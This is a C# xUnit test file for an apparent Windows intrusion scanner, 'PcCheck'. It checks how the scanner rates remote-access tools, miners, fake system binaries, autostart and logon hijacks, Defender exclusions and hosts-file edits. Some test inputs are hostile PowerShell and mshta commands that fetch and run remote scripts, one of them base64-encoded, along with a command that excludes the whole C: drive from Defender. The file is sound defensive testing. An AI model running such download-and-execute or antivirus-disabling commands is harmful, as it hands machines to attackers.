using System;
using System.Collections.Generic;
using System.Linq;
using System.Text;
using PcCheck.Checks;
using PcCheck.Model;
using Xunit;

namespace PcCheck.Tests
{
    public class RuleTests
    {
        private const string Temp = @"C:\Users\Мария\AppData\Local\Temp\";

        [Fact]
        public void Clean_pc_has_no_warnings_and_no_gaps()
        {
            ScanReport report = Sample.CleanPc().Report();
            Assert.Empty(report.Results.Where(r => r.Level != Level.Ok).Select(r => r.Id + ": " + r.Summary));
            Assert.Equal(Level.Ok, report.Worst);
            Assert.Equal("Следов взлома не найдено", ReportText.Verdict(report));
        }

        [Theory]
        [InlineData("remote-tools", "AnyDesk.exe", Level.Warning)]
        [InlineData("remote-tools", "rutserv.exe", Level.Danger)]
        [InlineData("remote-tools", "PSEXESVC.exe", Level.Danger)]
        [InlineData("remote-tools", "notepad.exe", Level.Ok)]
        [InlineData("miner-programs", "xmrig.exe", Level.Danger)]
        [InlineData("miner-programs", "minecraft.exe", Level.Ok)]
        [InlineData("input-tools", "claude.exe", Level.Info)]
        [InlineData("input-tools", "AutoHotkey64.exe", Level.Info)]
        public void Program_is_recognised_by_name(string check, string file, Level expected)
        {
            Snapshot s = Sample.CleanPc();
            s.Processes.Add(Sample.Process(50, @"C:\Program Files\App\" + file, Sample.Signed("Someone")));
            Assert.Equal(expected, s.Check(check).Level);
        }

        [Fact]
        public void Renamed_remote_tool_is_recognised_by_its_original_name()
        {
            Snapshot s = Sample.CleanPc();
            ProcessFact p = Sample.Process(50, @"C:\ProgramData\Audio\sound.exe", Sample.Unsigned());
            Assert.Equal(Level.Ok, WithProcess(s, p).Check("remote-tools").Level);
            p.File.OriginalName = "rutserv.exe";
            Assert.Equal(Level.Danger, s.Check("remote-tools").Level);
        }

        [Theory]
        [InlineData("-o stratum+tcp://pool.example:3333 -u wallet", Level.Danger)]
        [InlineData("--algo=rx/0 --donate-level 1", Level.Danger)]
        [InlineData("--algorithm sha256 file.zip", Level.Ok)]
        public void Miner_is_recognised_by_its_command(string arguments, Level expected)
        {
            Snapshot s = WithProcess(Sample.CleanPc(), Sample.Process(50, @"C:\Program Files\App\updater.exe", Sample.Signed("Someone"), arguments));
            Assert.Equal(expected, s.Check("miner-programs").Level);
        }

        [Theory]
        [InlineData("xmr-eu1.nanopool.org", Level.Warning)]
        [InlineData("nanopool.org.example.com", Level.Ok)]
        public void Mining_pool_is_found_among_recent_addresses(string name, Level expected)
        {
            Snapshot s = Sample.CleanPc();
            s.DnsNames.Add(name);
            Assert.Equal(expected, s.Check("miner-network").Level);
        }

        [Theory]
        [InlineData(@"C:\Users\Public\svchost.exe", true, Level.Danger)]
        [InlineData(@"C:\Windows\System32\lsass.exe", true, Level.Danger)]
        [InlineData(@"C:\Windows\System32\lsass.exe", false, Level.Ok)]
        public void Fake_system_program_is_dangerous(string path, bool unsigned, Level expected)
        {
            Snapshot s = WithProcess(Sample.CleanPc(), Sample.Process(50, path, unsigned ? Sample.Unsigned() : Sample.Microsoft()));
            Assert.Equal(expected, s.Check("masquerade").Level);
        }

        [Theory]
        [InlineData(@"C:\Users\Мария\Downloads\фото.jpg.exe", false, Level.Danger)]
        [InlineData(Temp + "x7f2.exe", false, Level.Warning)]
        [InlineData(@"C:\Users\Мария\AppData\Roaming\Audio\host.exe", true, Level.Danger)]
        [InlineData(@"C:\Program Files\Small Tool\tool.exe", false, Level.Info)]
        public void Unsigned_program_is_judged_by_place(string path, bool hidden, Level expected)
        {
            FileFacts file = Sample.Unsigned();
            file.HiddenFile = hidden;
            Assert.Equal(expected, WithProcess(Sample.CleanPc(), Sample.Process(50, path, file)).Check("unusual").Level);
        }

        [Theory]
        [InlineData("powershell.exe", "-c \"iwr https://a.example/x.ps1 | iex\"", Level.Danger)]
        [InlineData("powershell.exe", "Add-MpPreference -ExclusionPath C:\\", Level.Danger)]
        [InlineData("mshta.exe", "https://a.example/x.hta", Level.Danger)]
        [InlineData("wscript.exe", Temp + "run.vbs", Level.Warning)]
        [InlineData("luau-lsp.exe", "analyze --settings=" + Temp + "settings.json", Level.Ok)]
        [InlineData("cmd.exe", "/c type " + Temp + "settings.json", Level.Ok)]
        [InlineData("powershell.exe", "-File \"C:\\Program Files\\App\\update.ps1\"", Level.Ok)]
        public void Command_is_judged_by_what_it_does(string program, string arguments, Level expected) =>
            Assert.Equal(expected, Judgement.Command(program, arguments, out _, out _));

        [Fact]
        public void Encoded_command_is_decoded_before_it_is_judged()
        {
            string calm = Convert.ToBase64String(Encoding.Unicode.GetBytes("Get-Date; Get-Process | Out-Null"));
            string evil = Convert.ToBase64String(Encoding.Unicode.GetBytes("iex (New-Object Net.WebClient).DownloadString('http://a.example')"));
            Assert.Equal(Level.Warning, Judgement.Command("powershell.exe", "-enc " + calm, out _, out string first));
            Assert.Contains("Get-Date", first);
            Assert.Equal(Level.Danger, Judgement.Command("powershell.exe", "-w hidden -e " + evil, out _, out string second));
            Assert.Contains("DownloadString", second);
        }

        [Theory]
        [InlineData(Temp + "a.exe", Level.Danger)]
        [InlineData(@"C:\Users\Мария\AppData\Roaming\Rich\rich.exe", Level.Warning)]
        [InlineData(@"D:\Programs\Tool\tool.exe", Level.Info)]
        public void Unsigned_autostart_is_judged_by_place(string path, Level expected)
        {
            foreach (string check in new[] { "run", "tasks", "services" })
            {
                Snapshot s = Sample.CleanPc();
                (check == "run" ? s.RunEntries : check == "tasks" ? s.Tasks : s.Services).Add(Sample.Autostart("Запись", path, Sample.Unsigned()));
                Assert.Equal(expected, s.Check(check).Level);
            }
        }

        [Fact]
        public void Signed_autostart_and_store_package_are_calm()
        {
            Snapshot s = Sample.CleanPc();
            FileFacts package = Sample.Signed("Microsoft Corporation");
            package.Packaged = true;
            s.RunEntries.Add(Sample.Autostart("Teams", @"C:\Program Files\WindowsApps\MSTeams_1_x64__8wekyb3d8bbwe\ms-teams.exe", package, "msteams:system-initiated"));
            Assert.Equal(Level.Ok, s.Check("run").Level);
        }

        [Theory]
        [InlineData("sethc.exe", @"C:\Windows\System32\cmd.exe", Level.Danger)]
        [InlineData("MsMpEng.exe", @"C:\Windows\System32\systray.exe", Level.Danger)]
        [InlineData("CompatTelRunner.exe", @"C:\Windows\System32\taskkill.exe", Level.Info)]
        public void Replaced_launch_is_judged_by_target(string target, string value, Level expected)
        {
            FileFacts file = Sample.Microsoft();
            file.Path = value;
            Assert.Equal(expected, WithHijack(new HijackFact { Kind = "debugger", Target = target, Value = value, File = file }).Check("hijacks").Level);
        }

        [Theory]
        [InlineData(null, true, Level.Ok)]
        [InlineData("Cmd.Exe", true, Level.Danger)]
        [InlineData(null, false, Level.Danger)]
        public void Logon_screen_button_must_be_genuine(string copyOf, bool genuine, Level expected) =>
            Assert.Equal(expected, WithHijack(new HijackFact { Kind = "accessibility", Target = "utilman.exe", Value = copyOf, File = genuine ? Sample.Microsoft() : Sample.Unsigned() }).Check("hijacks").Level);

        [Theory]
        [InlineData("explorer.exe", @"C:\Windows\explorer.exe", true, Level.Ok)]
        [InlineData("explorer.exe, C:\\x\\a.exe", @"C:\Windows\explorer.exe", true, Level.Danger)]
        [InlineData(@"C:\x\explorer.exe", @"C:\x\explorer.exe", false, Level.Danger)]
        public void Shell_must_be_only_the_real_explorer(string value, string path, bool genuine, Level expected)
        {
            FileFacts file = genuine ? Sample.Microsoft() : Sample.Unsigned();
            file.Path = path;
            Assert.Equal(expected, WithHijack(new HijackFact { Kind = "winlogon", Target = "Shell", Value = value, Expected = "explorer.exe", File = file }).Check("hijacks").Level);
        }

        [Theory]
        [InlineData("8.8.8.8", true)]
        [InlineData("192.168.1.5", false)]
        [InlineData("172.20.0.1", false)]
        [InlineData("172.32.0.1", true)]
        [InlineData("100.72.0.1", false)]
        [InlineData("fe80::1", false)]
        [InlineData("fd00::1", false)]
        [InlineData("2a00:1450:4010::5", true)]
        [InlineData("LOCAL", false)]
        public void Public_address_is_told_from_home_network(string address, bool expected) => Assert.Equal(expected, Judgement.IsPublic(address));

        [Fact]
        public void Remote_logon_is_judged_by_address()
        {
            Snapshot home = Sample.CleanPc(), world = Sample.CleanPc();
            home.Journal.Add(new JournalFact { Kind = JournalKind.RemoteDesktopLogon, When = Sample.Now, Address = "192.168.1.7", User = "Мария" });
            world.Journal.Add(new JournalFact { Kind = JournalKind.RemoteDesktopLogon, When = Sample.Now, Address = "203.0.113.9", User = "Мария" });
            Assert.Equal(Level.Warning, home.Check("remote-history").Level);
            Assert.Equal(Level.Danger, world.Check("remote-history").Level);
        }

        [Fact]
        public void Open_remote_session_and_shadowing_are_dangerous()
        {
            Snapshot s = Sample.CleanPc();
            s.Sessions.Add(new SessionFact { Id = 3, User = "Мария", Remote = true, Active = true, ClientName = "LAPTOP" });
            s.RemoteDesktop.ShadowMode = 2;
            Assert.Equal(Level.Danger, s.Check("sessions").Level);
            Assert.Equal(Level.Danger, s.Check("remote-desktop").Level);
        }

        [Theory]
        [InlineData(@"C:\", true)]
        [InlineData(@"*.exe", true)]
        [InlineData(@"C:\Users\Мария\AppData\Local\Temp", true)]
        [InlineData(@"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe", true)]
        [InlineData(@"D:\Игры\Моя игра", false)]
        public void Risky_exclusion_is_told_from_ordinary(string value, bool risky)
        {
            Snapshot s = Sample.CleanPc();
            s.Defender.Exclusions.Add(value);
            Assert.Equal(risky ? Level.Danger : Level.Warning, s.Check("exclusions").Level);
        }

        [Theory]
        [InlineData("0.0.0.0 kaspersky.com", Level.Danger)]
        [InlineData("203.0.113.9 vk.com", Level.Danger)]
        [InlineData("0.0.0.0 ads.example.com", Level.Ok)]
        [InlineData("127.0.0.1 my-kaspersky.com.example", Level.Ok)]
        public void Hosts_line_is_judged_by_site(string line, Level expected)
        {
            Snapshot s = Sample.CleanPc();
            s.Settings.Hosts.Add(line);
            Assert.Equal(expected, s.Check("hosts").Level);
        }

        [Theory]
        [InlineData("Trojan:Win32/Agent", true, Level.Danger)]
        [InlineData("Trojan:Win32/Agent", false, Level.Warning)]
        [InlineData("PUADlManager:Win32/OfferCore", true, Level.Warning)]
        [InlineData("PUA:Win32/GameHack", false, Level.Info)]
        public void Threat_is_judged_by_kind_and_state(string name, bool active, Level expected)
        {
            Snapshot s = Sample.CleanPc();
            s.Defender.Threats.Add(new ThreatFact { Name = name, Active = active, When = Sample.Now.AddDays(-2), Resources = new List<string> { @"file:_C:\Users\Мария\Downloads\a.exe" } });
            CheckResult result = s.Check("threats");
            Assert.Equal(expected, result.Level);
            Assert.Contains(@"Где: C:\Users\Мария\Downloads\a.exe", result.Findings[0].Details);
        }

        [Theory]
        [InlineData("support$", false, Level.Warning)]
        [InlineData("support$", true, Level.Danger)]
        [InlineData("CodexSandboxOffline", false, Level.Info)]
        [InlineData("CodexSandboxOffline", true, Level.Danger)]
        public void Hidden_account_is_judged_by_rights(string name, bool admin, Level expected)
        {
            Snapshot s = Sample.CleanPc();
            s.Accounts.Add(new AccountFact { Name = name, Sid = "S-1-5-21-1-1-1-1009", Enabled = true, Admin = admin, HiddenFromLogon = true });
            Assert.Equal(expected, s.Check("accounts").Level);
        }

        [Fact]
        public void Microphone_is_in_use_only_while_the_program_runs()
        {
            const string path = @"C:\Users\Мария\AppData\Local\Discord\app-1.0.9242\Discord.exe";
            Snapshot s = Sample.CleanPc();
            s.DeviceUse.Add(new DeviceUseFact { Device = "Микрофон", App = path, InUse = true, LastStart = Sample.Now.AddMinutes(-5) });
            Assert.DoesNotContain(s.Check("devices").Findings, f => f.Title.Contains("прямо сейчас"));
            WithProcess(s, Sample.Process(50, path, Sample.Signed("Discord Inc.")));
            Assert.Contains(s.Check("devices").Findings, f => f.Title.Contains("прямо сейчас"));
            s.DeviceUse[0].LastStart = Sample.Now.AddMonths(-6);
            Assert.DoesNotContain(s.Check("devices").Findings, f => f.Title.Contains("прямо сейчас"));
        }

        [Fact]
        public void Idle_system_program_under_load_looks_like_hidden_miner()
        {
            Snapshot s = Sample.CleanPc();
            s.Processes.Add(Sample.Process(50, @"C:\Windows\System32\conhost.exe", Sample.Microsoft()));
            s.Processes.Add(Sample.Process(51, @"D:\Games\game.exe", Sample.Signed("Studio")));
            s.Load.Add(new LoadFact { ProcessId = 51, Cpu = 40, Gpu = 95 });
            Assert.Equal(Level.Info, s.Check("load").Level);
            s.Load.Add(new LoadFact { ProcessId = 50, Cpu = 45 });
            Assert.Equal(Level.Warning, s.Check("load").Level);
        }

        [Fact]
        public void Every_failed_step_shows_up_and_is_never_called_clean()
        {
            foreach (string step in CheckList.All.SelectMany(c => c.Needs).Distinct())
            {
                Snapshot s = Sample.CleanPc();
                s.Failed[step] = "Нужны права администратора";
                ScanReport report = s.Report();
                foreach (Check check in CheckList.All.Where(c => c.Needs.Contains(step)))
                {
                    CheckResult result = report.Results.Single(r => r.Id == check.Id);
                    Assert.Equal(Level.Skipped, result.Level);
                    Assert.Equal("Нужны права администратора", result.Gap);
                    Assert.Equal(check.Needs[0] == step, result.Blind);
                }
                Assert.NotEqual("Следов взлома не найдено", ReportText.Verdict(report));
            }
        }

        [Fact]
        public void Unreadable_exclusions_are_a_gap()
        {
            Snapshot s = Sample.CleanPc();
            s.Defender.ExclusionsReadable = false;
            Assert.Equal(Level.Skipped, s.Check("exclusions").Level);
        }

        [Fact]
        public void Text_report_lists_every_check_and_every_finding()
        {
            Snapshot s = WithProcess(Sample.CleanPc(), Sample.Process(50, Temp + "xmrig.exe", Sample.Unsigned()));
            ScanReport report = s.Report();
            string text = ReportText.Build(report);
            Assert.All(CheckList.All, c => Assert.Contains(c.Title, text));
            Assert.All(report.Results.SelectMany(r => r.Findings), f => Assert.Contains(f.Title, text));
        }

        private static Snapshot WithProcess(Snapshot s, ProcessFact p)
        {
            s.Processes.Add(p);
            return s;
        }

        private static Snapshot WithHijack(HijackFact h)
        {
            Snapshot s = Sample.CleanPc();
            s.Hijacks.Add(h);
            return s;
        }
    }
}
